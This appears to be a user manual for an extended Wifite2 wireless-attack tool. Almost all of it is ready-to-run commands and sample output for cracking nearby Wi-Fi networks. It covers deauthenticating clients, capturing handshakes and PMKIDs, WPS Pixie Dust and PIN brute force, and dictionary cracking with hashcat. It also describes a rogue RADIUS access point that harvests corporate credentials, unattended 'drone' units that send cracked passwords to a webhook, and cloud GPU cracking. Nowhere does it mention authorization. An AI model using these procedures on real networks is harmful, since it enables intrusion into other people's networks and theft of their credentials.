# Wifite2 2026 — User Manual

> Everything you need to know to operate Wifite2 2026 from first launch to getting results.

---

## Table of Contents

1. [First Launch](#1-first-launch)
2. [Command-Line Reference](#2-command-line-reference)
3. [Interactive Scan Mode](#3-interactive-scan-mode)
4. [Auto-Attack Mode](#4-auto-attack-mode)
5. [Selecting Targets](#5-selecting-targets)
6. [Understanding the Attack Output](#6-understanding-the-attack-output)
7. [Password Results](#7-password-results)
8. [Wordlist Strategy](#8-wordlist-strategy)
9. [Web Dashboard Operation](#9-web-dashboard-operation)
10. [Wardriving Mode](#10-wardriving-mode)
11. [WPA-Enterprise Mode](#11-wpa-enterprise-mode)
12. [Headless / Drone Mode](#12-headless--drone-mode)
13. [Swarm Mode (Multiple Adapters)](#13-swarm-mode-multiple-adapters)
14. [Cloud Cracking Mode](#14-cloud-cracking-mode)
15. [Troubleshooting](#15-troubleshooting)

---

## 1. First Launch

```bash
# Always run as root (monitor mode requires it)
sudo python3 wifite.py

# Quick start: scan + auto-attack everything
sudo python3 wifite.py --all

# Limit to WPA-only targets
sudo python3 wifite.py --wpa

# Use specific interface
sudo python3 wifite.py -i wlan1mon
```

On first run, Wifite will:
1. Auto-detect your wireless interface
2. Kill interfering processes (NetworkManager, wpa_supplicant) — use `--kill` to allow this
3. Set the adapter to monitor mode
4. Begin scanning
5. Display discovered networks in a table

```
 #    ESSID                BSSID              PWER  CH  AUTH  WPS  CLT
──────────────────────────────────────────────────────────────────────
 1    MyHomeNetwork        AA:BB:CC:DD:EE:FF   -45   6  WPA2       3
 2    TP-Link_2G           11:22:33:44:55:66   -67   1  WPA2  2.0  0
 3    Corp-Guest           CC:DD:EE:FF:00:11   -72   6  WPA2       12
 4    Hotel_WiFi           DD:EE:FF:00:11:22   -80  11  WPA        1
```

---

## 2. Command-Line Reference

### Core flags

| Flag | Description |
|------|-------------|
| `-i <interface>` | Specify wireless interface |
| `--kill` | Kill interfering processes automatically |
| `--all` | Auto-attack all discovered targets |
| `--wpa` | Only target WPA networks |
| `--wpa2` | Only target WPA2 networks |
| `--wps` | Only target WPS-enabled networks |
| `--wep` | Only target WEP networks |
| `--channel <1-13>` | Only scan specific channel |
| `--bssid <MAC>` | Attack only this specific BSSID |
| `--essid <name>` | Attack only networks matching this ESSID |

### Dictionary / Cracking

| Flag | Description |
|------|-------------|
| `--dict <path>` | Specify wordlist file |
| `--no-dict` | Skip wordlist / only use smart crack |
| `--crack` | Try to crack existing captures |
| `--hashcat` | Use hashcat (GPU) instead of aircrack |
| `--hashcat-rules <path>` | Custom hashcat rules file |

### Attack control

| Flag | Description |
|------|-------------|
| `--pmkid` | Enable PMKID clientless attack |
| `--no-pmkid` | Disable PMKID |
| `--wps-pin` | Enable WPS PIN brute force |
| `--wps-pixie` | Enable WPS Pixie Dust |
| `--no-wps` | Disable all WPS attacks |
| `--no-deauth` | Never send deauth frames (completely passive) |
| `--one-handshake` | Stop after first handshake capture |
| `--attack-min-power <dBm>` | Skip targets weaker than N dBm |

### 2026 Features

| Flag | Description |
|------|-------------|
| `--web` | Start web dashboard |
| `--web-port <port>` | Dashboard port (default: 8080) |
| `--cloud-endpoint <url>` | Cloud GPU crack endpoint |
| `--cloud-key <token>` | Cloud API authentication token |
| `--headless` | Run as daemon (no terminal UI) |
| `--gpio` | Wait for GPIO button press (Pi only) |
| `--timer <seconds>` | Auto-start after delay |
| `--webhook <url>` | POST results to webhook URL |
| `--swarm` | Enable multi-adapter swarm mode |
| `--wpa-enterprise` | Enable 802.1X rogue RADIUS mode |
| `--gps` | Enable GPS wardriving |
| `--warmap-port <port>` | Wardriving map port (default: 8081) |
| `--fuzz` | Enable firmware fuzzer |
| `--portal-clone` | Enable captive portal cloning |
| `--sdr` | Enable SDR/HackRF mode |
| `--ai` | Enable ML attack strategy (default: enabled) |

### Output / Control

| Flag | Description |
|------|-------------|
| `--verbose` / `-v` | Show more detail |
| `--debug` | Show all subprocess output |
| `--ignore-negative-one` | Ignore signal=-1 targets |
| `--skip-crack` | Don't crack captured handshakes |
| `--output-dir <path>` | Save handshakes to directory |
| `--cracked` | Show previously cracked networks |
| `--check <capfile>` | Check if capture contains valid handshake |
| `--crack <capfile>` | Crack a specific capture file |

---

## 3. Interactive Scan Mode

When Wifite finishes scanning, it shows a numbered list and waits:

```
Press Ctrl+C when ready...

 #    ESSID                BSSID              PWER  CH  AUTH  WPS  CLT
────────────────────────────────────────────────────────────────────────
 1    TP-Link_Abcd         AA:BB:CC:DD:EE:FF   -45   1  WPA2  2.0  0
 2    HomeNetwork          11:22:33:44:55:66   -55   6  WPA2       3
 3    Office-Corp          CC:DD:EE:FF:00:11   -60   6  WPA2       8

Select target(s) [1-3, 'all', or ctrl+c to exit]:
```

### Selection syntax
```
Enter target number:  1          → attack target #1 only
Multiple targets:     1,2,3      → attack #1, #2, #3
Range:                1-5        → attack first 5 targets
All:                  all        → attack everything
Quit:                 ctrl+c     → exit
```

### Column meanings
| Column | Meaning |
|--------|---------|
| `#` | Target number |
| `ESSID` | Network name |
| `BSSID` | MAC address of access point |
| `PWER` | Signal strength in dBm (closer to 0 = stronger) |
| `CH` | Wi-Fi channel (1–13 for 2.4GHz, 36–165 for 5GHz) |
| `AUTH` | Encryption type |
| `WPS` | WPS version if enabled |
| `CLT` | Number of associated clients |

---

## 4. Auto-Attack Mode

```bash
sudo python3 wifite.py --all --kill
```

Wifite will:
1. Scan for 60 seconds (configurable)
2. Sort targets by signal strength
3. Attack each target in order

### AI-selected attack order (ml_strategy.py)
For each target, the attack brain scores all possible attacks and runs them in optimized order:
```
Target: TP-Link_Abcd (WPA2, WPS 2.0, 0 clients, -45dBm)
  [AI] Predicting best attack...
  [AI] wps_pixie  ████████████████████ 90%  — WPS+known-vuln OUI
  [AI] pmkid      ██████████████░░░░░░ 70%  — WPA2 clientless
  [AI] handshake  ████████████░░░░░░░░ 60%  — 0 clients (lower)
  [+] Starting: WPS Pixie Dust...
```

---

## 5. Selecting Targets

### Filter by encryption
```bash
sudo python3 wifite.py --wpa2    # WPA2 only
sudo python3 wifite.py --wep     # WEP only (instant crack)
sudo python3 wifite.py --wps     # WPS-enabled only
```

### Filter by signal
```bash
sudo python3 wifite.py --attack-min-power -70
# Only attack networks with signal stronger than -70 dBm
```

### Target specific network
```bash
sudo python3 wifite.py --bssid AA:BB:CC:DD:EE:FF
sudo python3 wifite.py --essid "TargetNetwork"
```

---

## 6. Understanding the Attack Output

### PMKID Attack
```
[*] Target: TP-Link_Abcd (AA:BB:CC:DD:EE:FF) ch 1 WPA2
[+] Listening for PMKID from AA:BB:CC:DD:EE:FF
    [→] hcxdumptool capturing on wlan1mon...
[+] PMKID captured! (took 12 seconds)
[+] Converting to hashcat format...
[+] Smart crack: trying likely passwords first...
[+]   Quick-crack: vendor defaults...        ← checks 14 defaults
[+]   Quick-crack: ESSID candidates...       ← checks 200+ ESSID combos
[+] OSINT wordlist: 430 candidates generated
[+]   Quick-crack: OSINT wordlist (deep)...  ← OSINT mutations
[+] Cracked via ESSID-based password!
[+] Key: TP-Link2024!
```

### Handshake Attack
```
[*] Target: HomeNetwork (11:22:33:44:55:66) ch 6 WPA2
[+] Monitoring for handshakes on ch 6...
[+] 3 clients associated
[+] Sending deauth to client 33:44:55:66:77:88 (2 packets)
[+] Handshake captured! (00:11 elapsed)
[+] Handshake: BSSID=11:22:33:44:55:66, ESSID=HomeNetwork
[+] Running hashcat -m 22000...
[*] Trying wordlist: /usr/share/wordlists/rockyou.txt
[*] Progress: 2,345,678 / 14,344,392 (16.3%)
[+] Cracked! Key: myhome12345
```

### Failed Attack
```
[!] WPS: Pixie Dust failed (router not vulnerable)
[!] WPS: PIN brute force will take too long (rate limited)
[*] Falling back to PMKID...
[+] PMKID captured
[!] Quick-crack: no match in vendor/ESSID/OSINT
[*] Starting full wordlist attack...
[*] Wordlist exhausted. No password found.
[!] Attack failed for HomeNetwork
```

---

## 7. Password Results

Cracked passwords are saved to `cracked.txt` in the current directory:

```
HomeNetwork (11:22:33:44:55:66): myhome12345
TP-Link_Abcd (AA:BB:CC:DD:EE:FF): TP-Link2024!
```

View previously cracked networks:
```bash
python3 wifite.py --cracked
```

WPA-Enterprise results (MSCHAPv2):
```
~/.wifite/wpe_AABBCCDDEEFF.txt:
CORP\alice::CORP:aabbccddeeff0011:22334455...  (hashcat format)

~/.wifite/captured_creds.jsonl:
{"time":"2026-03-01T21:55:00","essid":"Corp-Guest","email":"alice","password":"Passw0rd!"}
```

---

## 8. Wordlist Strategy

### Recommended wordlist hierarchy
```bash
# Fast micro-wordlists (auto-generated, milliseconds)
~/.wifite/essid_*.txt    ← ESSID-based
~/.wifite/vendor*.txt    ← Vendor defaults

# Standard
/usr/share/wordlists/rockyou.txt        (14 million, 134 MB)

# Better
/usr/share/wordlists/rockyou2021.txt    (8.4 billion, 92 GB — if you have space)

# Targeted generation
python3 -c "
from wifite.util.osint_wordlist import OSINTWordlistGenerator
path = OSINTWordlistGenerator('TargetSSID', 'AA:BB:CC:DD:EE:FF').generate()
print(path)
"
```

### Using custom wordlists
```bash
sudo python3 wifite.py --dict /path/to/my/wordlist.txt
```

### Combine wordlists with rules
Wifite's hashcat pipeline automatically applies:
1. `best64.rule` (64 common mutations like append numbers, capitalize first)
2. `rockyou-30000.rule` (30,000 real-world patterns)
3. `dive.rule` (comprehensive)

---

## 9. Web Dashboard Operation

### Start with dashboard
```bash
sudo python3 wifite.py --web --web-port 8080 --kill
```

### Access
- Local machine: `http://localhost:8080`
- From phone on same network: `http://192.168.1.100:8080`
- From anywhere (if port-forwarded): `http://your-ip:8080`

### What the dashboard shows
| Section | Content |
|---------|---------|
| **Networks** | Live target list sorted by signal |
| **Active Attacks** | Progress bars for ongoing attacks |
| **Cracked** | Recovered passwords with copy button |
| **Log Terminal** | Live output from wifite process |

### Dashboard controls
- **⚡ Attack All** button on each target card → triggers full attack pipeline
- **🔇 PMKID** button → triggers PMKID-only (stealthy, no deauth)
- **Copy** button on cracked passwords → copies to clipboard
- Signal bars: `▂▄▆█` = -70, -60, -50, -40+ dBm

---

## 10. Wardriving Mode

```bash
# With GPS hardware
sudo python3 wifite.py --gps --warmap-port 8081

# View map
# Open browser: http://localhost:8081
```

### What happens
1. GPS fix is acquired (or simulated if no hardware)
2. Every discovered network is logged to `~/.wifite/wardriver.db`
3. The Leaflet.js map at `:8081` shows colored pins for every network
4. Map auto-refreshes every 5 seconds

### Export data
Wifite auto-exports after session, or manually:
```python
from wifite.util.wardriver import Wardriver
wd = Wardriver()
wd.export_kml('/tmp/results.kml')   # Google Earth
wd.export_csv('/tmp/results.csv')   # Wigle.net upload
```

---

## 11. WPA-Enterprise Mode

```bash
sudo python3 wifite.py --wpa-enterprise --bssid CC:DD:EE:FF:00:11
# or for auto-detection of enterprise networks:
sudo python3 wifite.py --wpa-enterprise --all
```

### Requirements
```bash
sudo apt install hostapd-wpe asleap
```

### What you'll see
```
[+] WPA-Enterprise Attack: targeting Corp-Guest
[+] Deploying rogue RADIUS server (hostapd-wpe)...
[+] Rogue RADIUS AP running — waiting for clients to connect...
[!] Corporate clients will auto-probe for known ESSIDs...

[+] [WPE] Captured: CORP\alice
    Challenge: aabbccddeeff0011
    Response:  22334455667788...
[+] Cracked via asleap: CORP\alice : Passw0rd!
[+] Hashes saved: ~/.wifite/wpe_CCDDEEFF0011.txt
[+] Crack with: hashcat -m 5600 ~/.wifite/wpe_CCDDEEFF0011.txt rockyou.txt
```

---

## 12. Headless / Drone Mode

### Run immediately
```bash
sudo python3 wifite.py --headless -i wlan1mon --dict /usr/share/wordlists/rockyou.txt
```

### GPIO button mode (Raspberry Pi)
```bash
sudo python3 wifite.py --headless --gpio
# LED on PIN 22 will flash when scanning starts (after button press)
# LED on PIN 23 will flash when password is cracked
```

### Timer mode (auto-start after delay)
```bash
sudo python3 wifite.py --headless --timer 300
# Starts automatically 5 minutes after launch
```

### Webhook notifications
```bash
sudo python3 wifite.py --headless --webhook https://hooks.slack.com/services/XXXX
# When a password is cracked, JSON is POSTed to the webhook
```

### Install as system service (Pi)
```bash
python3 -c "from wifite.util.headless_mode import generate_systemd_service; generate_systemd_service()"
sudo systemctl enable wifite-headless
sudo systemctl start wifite-headless
```

---

## 13. Swarm Mode (Multiple Adapters)

```bash
sudo python3 wifite.py --swarm
```

### What happens
1. Wifite discovers all available wireless interfaces
2. Assigns each adapter a static channel (1, 6, 11, 36, 149...)
3. Sets all to monitor mode simultaneously
4. Runs airodump-ng on each in parallel
5. Merges all target lists into one unified view

### Manual channel assignment
```python
from wifite.util.swarm_manager import SwarmManager
swarm = SwarmManager()
swarm.configure_swarm(
    interfaces=['wlan1', 'wlan2', 'wlan3', 'wlan4'],
    channel_plan=[1, 6, 11, 36]
)
swarm.start()
```

---

## 14. Cloud Cracking Mode

### Setup your GPU rig
1. On your remote machine (with GPU):
```bash
pip install fastapi uvicorn hashcat
# See the server template in wifite/util/cloud_crack.py (commented section)
# Start:
uvicorn cloud_server:app --host 0.0.0.0 --port 9000
```

2. On your local machine:
```bash
sudo python3 wifite.py \
    --cloud-endpoint https://your-rig-ip:9000 \
    --cloud-key your-secret-token
```

### What happens
1. Handshake/PMKID is captured locally
2. Hash file uploaded to remote GPU rig
3. Wifite continues scanning the next target while remote machine cracks
4. When crack completes, result returned and displayed

---

## 15. Troubleshooting

### "Interface not found"
```bash
iwconfig                    # List wireless interfaces
sudo airmon-ng check kill   # Kill conflicting processes
sudo airmon-ng start wlan1  # Try starting monitor mode manually
```

### "PMKID capture: no output"
```bash
# Verify hcxdumptool installed
which hcxdumptool
# Try manually:
sudo hcxdumptool --enable_status=1 -o test.pcapng wlan1mon
```

### "Hashcat not found" or "No GPU"
```bash
which hashcat
hashcat -I         # lists detected GPU devices
# If empty: install CUDA/ROCm drivers first
```

### "Web dashboard won't start"
```bash
pip3 install fastapi uvicorn websockets
python3 -c "import fastapi, uvicorn; print('OK')"
```

### "GPS no fix"
```bash
# Check if gpsd is running:
systemctl status gpsd
# Test GPS device:
gpsmon /dev/ttyUSB0
# Or check dmesg for device:
dmesg | grep -i tty
```

### Adapter not injecting
```bash
# Verify injection:
sudo aireplay-ng --test wlan1mon
# Expected: "Injection is working!"
# If not: adapter may not support injection, try a different adapter
```
